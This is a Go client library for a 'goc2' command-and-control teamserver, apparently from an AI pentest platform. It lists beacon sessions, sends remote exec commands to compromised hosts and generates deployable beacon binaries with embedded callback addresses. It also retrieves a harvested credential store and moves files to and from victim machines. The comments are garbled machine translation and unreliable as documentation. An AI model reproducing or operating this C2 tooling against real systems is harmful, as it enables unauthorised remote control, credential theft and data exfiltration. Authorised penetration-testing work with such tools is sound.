// Package c2client — goc2 teamserver manage API of Go customerend（portself AI-PENTEST
// backend/app/core/goc2.py）。C2 corebystandalonerunof goc2-server 承载
// （/api/v1/c2/* 契约），thispackageonlydo HTTP forconnect，notportservicedevicethisbody。
//
// configuration：environmentvariable GOC2_URL（default http://172.25.0.1:18400，compose netclose → lodgehost
// admin face）、GOC2_TOKEN（default goc2-admin）。
package c2client

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"strings"
	"sync"
	"time"
)

// DefaultURL maintainand Python sideonecause；DefaultToken alreadyremove（2026-11-04 selfaudit 1934）：
// staticdefault token = anynotchangeconfigurationofdeploytotalenjoysameonecredential。appear fail-closed——mustexplicitconfiguration
// GOC2_TOKEN environmentvariableorplatformsettingshereof c2_token，elsethen C2 callreturnclarifyerror。
const (
	DefaultURL = "http://172.25.0.1:18400"
)

// Config goc2 admin faceconnectionconfiguration。
type Config struct {
	BaseURL string
	Token   string
}

// FromEnv fromenvironmentvariableconstructbuildconfiguration（defaultbackexitdefaultvalue）。
func FromEnv() Config {
	u := strings.TrimSpace(os.Getenv("GOC2_URL"))
	if u == "" {
		u = DefaultURL
	}
	t := strings.TrimSpace(os.Getenv("GOC2_TOKEN")) // empty=notconfiguration；callsideforempty token tooutputclarifyerror
	return Config{BaseURL: strings.TrimRight(u, "/"), Token: t}
}

// ---- fullscopedefaultconfiguration（server sideuse settings coverage，excellentfirstlevel：settings > env > built-indefault） ----

var (
	defaultMu       sync.RWMutex
	defaultCfg      Config
	defaultCfgValid bool
)

// SetDefault servicestart/settingschangewhenwriteenterofrunwhendefaultconfiguration。
func SetDefault(cfg Config) {
	defaultMu.Lock()
	defaultCfg, defaultCfgValid = cfg, strings.TrimSpace(cfg.BaseURL) != ""
	defaultMu.Unlock()
}

// CurrentOrDefault currenttake effectconfiguration：settings coverage → env → built-indefault。
func CurrentOrDefault() Config {
	defaultMu.RLock()
	defer defaultMu.RUnlock()
	if defaultCfgValid {
		return defaultCfg
	}
	return FromEnv()
}

// Client goc2 admin API customerend。
type Client struct {
	cfg Config
	hc  *http.Client
}

func New(cfg Config) *Client {
	if cfg.BaseURL == "" {
		cfg = CurrentOrDefault()
	}
	return &Client{cfg: cfg, hc: &http.Client{Timeout: 20 * time.Second}}
}

// Request passuserequest：return goc2 of {"data":...} originalpackage裹。error契约is
// {"detail": ...} + HTTP statuscode。
func (c *Client) Request(ctx context.Context, method, path string, params url.Values, jsonBody any) (map[string]any, error) {
	u := c.cfg.BaseURL + "/api/v1/c2" + path
	if len(params) > 0 {
		u += "?" + params.Encode()
	}
	var body io.Reader
	if jsonBody != nil {
		b, err := json.Marshal(jsonBody)
		if err != nil {
			return nil, err
		}
		body = bytes.NewReader(b)
	}
	if strings.TrimSpace(c.cfg.Token) == "" {
		return nil, fmt.Errorf("goc2 notconfigurationaccess token：pleaseinplatformsettings（orenvironmentvariable GOC2_TOKEN）hereconfiguration c2_token（selfaudit 1934 afternotagainmentionsupplydefault token）")
	}
	req, err := http.NewRequestWithContext(ctx, method, u, body)
	if err != nil {
		return nil, err
	}
	req.Header.Set("Authorization", "Bearer "+c.cfg.Token)
	if jsonBody != nil {
		req.Header.Set("Content-Type", "application/json")
	}
	resp, err := c.hc.Do(req)
	if err != nil {
		return nil, fmt.Errorf("goc2 notcanreach（%s）: %w", c.cfg.BaseURL, err)
	}
	defer resp.Body.Close()
	raw, err := io.ReadAll(io.LimitReader(resp.Body, 64<<20)) // DLL+trailer of JSON canreach ~25MB（b64 膨胀），16MB sessiontruncatecauseparsefailed
	if err != nil {
		return nil, err
	}
	var payload map[string]any
	if err := json.Unmarshal(raw, &payload); err != nil {
		return nil, fmt.Errorf("goc2 returnnon JSON（HTTP %d）", resp.StatusCode)
	}
	if resp.StatusCode >= 400 {
		detail, _ := payload["detail"].(string)
		if detail == "" {
			detail = fmt.Sprintf("goc2 HTTP %d", resp.StatusCode)
		}
		return payload, fmt.Errorf("%s", detail)
	}
	return payload, nil
}

// data mentionget {"data":...} package裹hereof data field（nothenwholepackagereturn）。
func unwrap(payload map[string]any) map[string]any {
	if d, ok := payload["data"].(map[string]any); ok {
		return d
	}
	return payload
}

// ClientSummary beacon sessionsummaryfield（JSON direct透pass goc2 return）。
type ClientSummary = map[string]any

// ListClients GET /clients — beacon sessioncolumntable。
func (c *Client) ListClients(ctx context.Context, params url.Values) ([]any, error) {
	payload, err := c.Request(ctx, http.MethodGet, "/clients", params, nil)
	if err != nil {
		return nil, err
	}
	if arr, ok := payload["data"].([]any); ok {
		return arr, nil
	}
	if d, ok := unwrap(payload)["clients"].([]any); ok {
		return d, nil
	}
	return []any{}, nil
}

// GetClient GET /clients/{id} — singlesessiondetails。
func (c *Client) GetClient(ctx context.Context, sessionID string) (map[string]any, error) {
	payload, err := c.Request(ctx, http.MethodGet, "/clients/"+url.PathEscape(sessionID), nil, nil)
	if err != nil {
		return nil, err
	}
	return unwrap(payload), nil
}

// DeleteClient DELETE /clients/{id} — closesession。
func (c *Client) DeleteClient(ctx context.Context, sessionID string) error {
	_, err := c.Request(ctx, http.MethodDelete, "/clients/"+url.PathEscape(sessionID), nil, nil)
	return err
}

// EnqueueTask POST /clients/{id}/tasks — taskbelowsend，return task_id。
// compatible映射：exec taskparameter command → Go beacon of cmd（and Python sideonecause）。
func (c *Client) EnqueueTask(ctx context.Context, clientID, taskType string, args map[string]any) (string, error) {
	if args == nil {
		args = map[string]any{}
	}
	if taskType == "exec" {
		if cmd, ok := args["command"]; ok {
			if _, has := args["cmd"]; !has {
				args["cmd"] = cmd
			}
			delete(args, "command")
		}
	}
	payload, err := c.Request(ctx, http.MethodPost, "/clients/"+url.PathEscape(clientID)+"/tasks", nil,
		map[string]any{"type": taskType, "args": args})
	if err != nil {
		return "", err
	}
	id, _ := unwrap(payload)["taskId"].(string)
	return id, nil
}

// ListTasks GET /clients/{id}/tasks — taskcolumntable（containresult，useatroundinquiregetbackoutput）。
func (c *Client) ListTasks(ctx context.Context, sessionID string, params url.Values) ([]any, error) {
	payload, err := c.Request(ctx, http.MethodGet, "/clients/"+url.PathEscape(sessionID)+"/tasks", params, nil)
	if err != nil {
		return nil, err
	}
	if arr, ok := payload["data"].([]any); ok {
		return arr, nil
	}
	if d, ok := unwrap(payload)["tasks"].([]any); ok {
		return d, nil
	}
	return []any{}, nil
}

// ListListeners GET /listeners — 监听devicecolumntable。
func (c *Client) ListListeners(ctx context.Context) ([]any, error) {
	payload, err := c.Request(ctx, http.MethodGet, "/listeners", nil, nil)
	if err != nil {
		return nil, err
	}
	if arr, ok := payload["data"].([]any); ok {
		return arr, nil
	}
	if d, ok := unwrap(payload)["listeners"].([]any); ok {
		return d, nil
	}
	return []any{}, nil
}

// DeleteListener DELETE /listeners/{id}。
func (c *Client) DeleteListener(ctx context.Context, id string) error {
	_, err := c.Request(ctx, http.MethodDelete, "/listeners/"+url.PathEscape(id), nil, nil)
	return err
}

// GeneratePayload generatecandirectdeployof beacon twoentermake（goc2 /api/v1/c2/generate）。
// connectionparameter（server/listener/encoder）incompilewheninsideembed——downloadi.e.use，no need tocommandrowparameter。
// return：twoentermake + 元data（filename/format/language/server/size/encoder）。
func (c *Client) GeneratePayload(ctx context.Context, listenerID, format, server string) ([]byte, map[string]any, error) {
	body := map[string]any{
		"listener_id": listenerID,
		"format":      format,
	}
	if strings.TrimSpace(server) != "" {
		body["server"] = strings.TrimSpace(server) // backconnectaddresscoverage（defaultrequest Host+listenerport）
	}
	resp, err := c.Request(ctx, http.MethodPost, "/generate", nil, body)
	if err != nil {
		return nil, nil, err
	}
	b64, _ := resp["binary_b64"].(string)
	if b64 == "" {
		detail, _ := resp["detail"].(string)
		if detail == "" {
			detail = fmt.Sprintf("%v", resp)
		}
		return nil, nil, fmt.Errorf("goc2 notreturntwoentermake: %s", detail)
	}
	raw, err := base64.StdEncoding.DecodeString(b64)
	if err != nil {
		return nil, nil, fmt.Errorf("binary_b64 solvecodefailed: %w", err)
	}
	meta := map[string]any{}
	for k, v := range resp {
		if k != "binary_b64" {
			meta[k] = v
		}
	}
	return raw, meta, nil
}

// ListCredentials GET /credentials — credentiallibrary。
func (c *Client) ListCredentials(ctx context.Context) ([]any, error) {
	payload, err := c.Request(ctx, http.MethodGet, "/credentials", nil, nil)
	if err != nil {
		return nil, err
	}
	if arr, ok := payload["data"].([]any); ok {
		return arr, nil
	}
	if d, ok := unwrap(payload)["credentials"].([]any); ok {
		return d, nil
	}
	return []any{}, nil
}

// UpdateNotes PUT /clients/{id}/notes — sessionnote（CS note）。
func (c *Client) UpdateNotes(ctx context.Context, sessionID, notes string) error {
	_, err := c.Request(ctx, "PUT", "/clients/"+url.PathEscape(sessionID)+"/notes", nil,
		map[string]any{"notes": notes})
	return err
}

// ---- CS sessionfeaturesealinstall（nativetasktype） ----

// Download downloadfile：output is base64(filecontent)。
func (c *Client) Download(ctx context.Context, sessionID, path string) (string, error) {
	payload, err := c.Request(ctx, "POST", "/clients/"+url.PathEscape(sessionID)+"/tasks", nil,
		map[string]any{"type": "download", "args": map[string]any{"path": path}})
	if err != nil {
		return "", err
	}
	id, _ := unwrap(payload)["taskId"].(string)
	return id, nil
}

// Upload uploadfile：data is base64（goc2 fieldnameis data，non content）。
func (c *Client) Upload(ctx context.Context, sessionID, path, b64 string) (string, error) {
	payload, err := c.Request(ctx, "POST", "/clients/"+url.PathEscape(sessionID)+"/tasks", nil,
		map[string]any{"type": "upload", "args": map[string]any{"path": path, "data": b64}})
	if err != nil {
		return "", err
	}
	id, _ := unwrap(payload)["taskId"].(string)
	return id, nil
}

// Sleep tunewholeheartskipinterval。
func (c *Client) Sleep(ctx context.Context, sessionID string, interval float64, jitter float64) (string, error) {
	payload, err := c.Request(ctx, "POST", "/clients/"+url.PathEscape(sessionID)+"/tasks", nil,
		map[string]any{"type": "sleep", "args": map[string]any{"interval": interval, "jitter": jitter}})
	if err != nil {
		return "", err
	}
	id, _ := unwrap(payload)["taskId"].(string)
	return id, nil
}
